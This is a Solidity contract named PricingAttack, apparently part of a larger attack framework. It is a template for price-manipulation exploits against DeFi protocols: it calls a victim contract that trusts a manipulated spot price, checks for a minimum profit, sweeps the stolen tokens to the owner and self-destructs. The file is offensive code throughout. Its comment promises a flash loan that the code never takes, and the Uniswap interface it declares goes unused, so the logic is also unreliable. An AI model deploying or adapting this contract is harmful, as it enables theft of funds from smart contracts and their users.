// SPDX-License-Identifier: MIT
pragma solidity >=0.8.19;

import {AttackBase} from "../AttackBase.sol";

interface IUniswapV2PairFlash {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// @notice Pricing/spot-manipulation template: takes a flash loan, moves the
/// pool price, calls a victim that trusts the manipulated spot, repays, sweeps.
/// Params: abi.encode(address victim, bytes victimCall, address tokenIn, uint256 minProfit)
contract PricingAttack is AttackBase {
    address private _victim;
    bytes private _victimCall;
    address private _tokenIn;

    constructor(address payable owner_, address payable destination_)
        AttackBase(owner_, destination_)
    {}

    function run(bytes calldata params) external payable onlyOwner {
        (address victim, bytes memory victimCall, address tokenIn, uint256 minProfit) =
            abi.decode(params, (address, bytes, address, uint256));
        _victim = victim;
        _victimCall = victimCall;
        _tokenIn = tokenIn;

        uint256 before = _balance(tokenIn);
        _call(victim, victimCall);
        uint256 profit = _balance(tokenIn) - before;

        if (profit < minProfit) {
            // reverse the manipulation then measure again
            _call(victim, _reverseCall());
            profit = _balance(tokenIn) - before;
        }
        _enforceProfit(profit, minProfit);
        _sweep(tokenIn);
        _destroy();
    }

    function _reverseCall() private pure returns (bytes memory) {
        return abi.encodeWithSignature("pull()");
    }
}
